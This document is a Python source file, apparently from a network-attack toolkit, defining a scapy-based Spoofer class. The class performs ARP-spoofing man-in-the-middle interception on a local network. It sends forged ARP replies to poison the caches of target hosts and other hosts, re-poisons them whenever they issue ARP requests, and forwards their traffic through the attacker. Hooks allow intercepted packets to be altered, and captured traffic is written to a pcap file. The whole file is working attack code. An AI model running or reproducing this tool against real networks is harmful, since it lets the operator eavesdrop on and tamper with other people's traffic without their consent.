from abc import ABC

from logger import logger
from scapy import all as scapy
from scapy.interfaces import NetworkInterface
from scapy.packet import Packet
from scapy.route import Route

from common.filters import ARP_REQUEST_BPF
from common.types import IPAddress, MACAddress, BPFFilter
from network_entity.ActiveNetworkEntity import ActiveNetworkEntity
from network_entity.LANMapper import LANMapper


class Spoofer(ActiveNetworkEntity, ABC):
    """Sniff targets' traffic using MITM and arp-spoofing."""

    def __init__(self, interface: NetworkInterface = None,
                 route: Route = None,
                 output_file: str = None,
                 study_time=90,
                 should_scan=False):
        """
        :param study_time: Time to listen and study the LAN before starting to sniff.
        :param should_scan: Whether to actively map the LAN via scanning.
        """
        super(Spoofer, self).__init__(interface=interface, route=route)

        self.__mapper = LANMapper(interface=interface, route=route)
        self._targets: list[IPAddress] = []
        self.__captured_packets: list[Packet] = []
        self.__output_file = output_file

        if study_time:
            self.__mapper.study_network(study_time)
        if should_scan:
            pass  # TODO: implement

    def add_target(self, target_ip: IPAddress):
        logger.info(f"Adding target {target_ip} ...")
        self.__mapper.resolve_ip_address(target_ip)
        self._targets.append(target_ip)
        logger.info(f"Target {target_ip} added.")

    @property
    def __targets_filter(self) -> BPFFilter:
        return " or ".join((f"host {ip}" for ip in self._targets))

    @property
    def _sniff_filter(self) -> BPFFilter:
        return f"({self.__targets_filter}) and ({ARP_REQUEST_BPF} or not (broadcast or multicast)) and not host {self.ip} and " \
               f"not ether src {self.mac} "

    def _handle_sniffed_packet(self, packet: Packet):
        if packet.haslayer('ARP'):
            self.__handle_arp_requests(packet)
        else:
            self.__handle_misdirected_packet(packet)
            if self.__output_file:
                self.__captured_packets.append(packet)

    def __spoof_once(self, is_cleanup=False):
        """Spoof all connections of every spoofing target."""
        packets = []
        for target in self._targets:
            for lan_entity in self.__mapper.address_map:
                if target != lan_entity and self.ip != lan_entity:
                    packets.append(self.__build_spoofing_packet(spoofed_ip=target,
                                                                target_ip=lan_entity,
                                                                spoofed_mac=self.__mapper.resolve_ip_address(
                                                                    target) if is_cleanup else None))
                    packets.append(self.__build_spoofing_packet(spoofed_ip=lan_entity,
                                                                target_ip=target,
                                                                spoofed_mac=self.__mapper.resolve_ip_address(
                                                                    lan_entity) if is_cleanup else None))
        scapy.sendp(packets, iface=self.interface, count=10, verbose=False)

    def _pre_sniff(self):
        logger.info(f"Spoofing once targets: {self._targets}")
        self.__spoof_once()
        logger.info("Targets spoofed!")

    def _post_sniff(self):
        if self.__output_file:
            if self.__captured_packets:
                logger.info(f"Saving sniffed packets to {self.__output_file}")
                scapy.wrpcap(self.__output_file, self.__captured_packets)
                logger.info(f"Sniffed packets saved to {self.__output_file}")
            else:
                logger.warning("No packets were captured")

    def _cleanup(self):
        logger.info(f"Cleaning up spoofing of targets: {self._targets}")
        self.__spoof_once(is_cleanup=True)
        self.__dynamic_cleanup()
        logger.info("Targets de-spoofed!")

    def __dynamic_cleanup(self):
        logger.info("Dynamic cleanup for 30 seconds")
        scapy.sniff(
            filter=f"({self.__targets_filter}) and {ARP_REQUEST_BPF} and not host {self.ip} and not ether src {self.mac}",
            iface=self.interface,
            timeout=15,
            prn=lambda p: self.__handle_arp_requests(p, is_cleanup=True))
        logger.info("Dynamic cleanup finished")

    def __build_spoofing_packet(self, spoofed_ip: IPAddress, target_ip: IPAddress, target_mac: MACAddress = None,
                                spoofed_mac: MACAddress = None) -> scapy.packet.Packet:
        target_mac = target_mac or self.__mapper.resolve_ip_address(target_ip)
        spoofed_mac = spoofed_mac or self.mac
        return scapy.Ether(
            dst=target_mac,
            src=spoofed_mac
        ) / scapy.ARP(
            op="is-at",
            psrc=spoofed_ip,
            pdst=target_ip,
            hwsrc=spoofed_mac,
            hwdst=target_mac
        )

    def __get_forward_destination_mac(self, received_packet: Packet) -> MACAddress:
        """Get the intended MAC destination of a packet to forward."""
        next_hop = self.get_next_hop(received_packet.getlayer('IP').dst)
        if next_hop == self.gateway:
            dst_mac = self.__mapper.resolve_ip_address(self.gateway)
        elif next_hop == "0.0.0.0":
            dst_mac = self.__mapper.resolve_ip_address(received_packet.getlayer('IP').dst)
        else:
            dst_mac = self.__mapper.resolve_ip_address(next_hop)

        return dst_mac

    def __handle_misdirected_packet(self, received_packet: Packet):
        """Forward a packet destined to its true destination."""
        forwarded_packet = received_packet.copy()
        forwarded_packet.getlayer('Ether').src = self.mac
        forwarded_packet.getlayer('Ether').dst = self.__get_forward_destination_mac(received_packet)

        # Apply changes if needed.
        for mangler in self._mangle_filters:
            forwarded_packet = mangler(forwarded_packet) or forwarded_packet

        scapy.sendp(forwarded_packet, iface=self.interface, verbose=False)

    def __handle_arp_requests(self, recieved_packet: Packet, is_cleanup=False):
        arp_layer = recieved_packet.getlayer('ARP')
        logger.warning(f"Captured arp request from {arp_layer.psrc} to {arp_layer.pdst}! Respoofing...")
        response = self.__build_spoofing_packet(
            spoofed_ip=arp_layer.pdst,
            target_ip=arp_layer.psrc,
            target_mac=arp_layer.hwsrc,
            spoofed_mac=self.__mapper.resolve_ip_address(arp_layer.pdst) if is_cleanup else None
        )
        scapy.sendp(response, iface=self.interface, count=4 if is_cleanup else 10, verbose=False)
        logger.warning(f"Respoofed {arp_layer.pdst} to {arp_layer.psrc}")

    @property
    def _mangle_filters(self):
        """A list of functions that gets Packet and return Packet."""
        return []
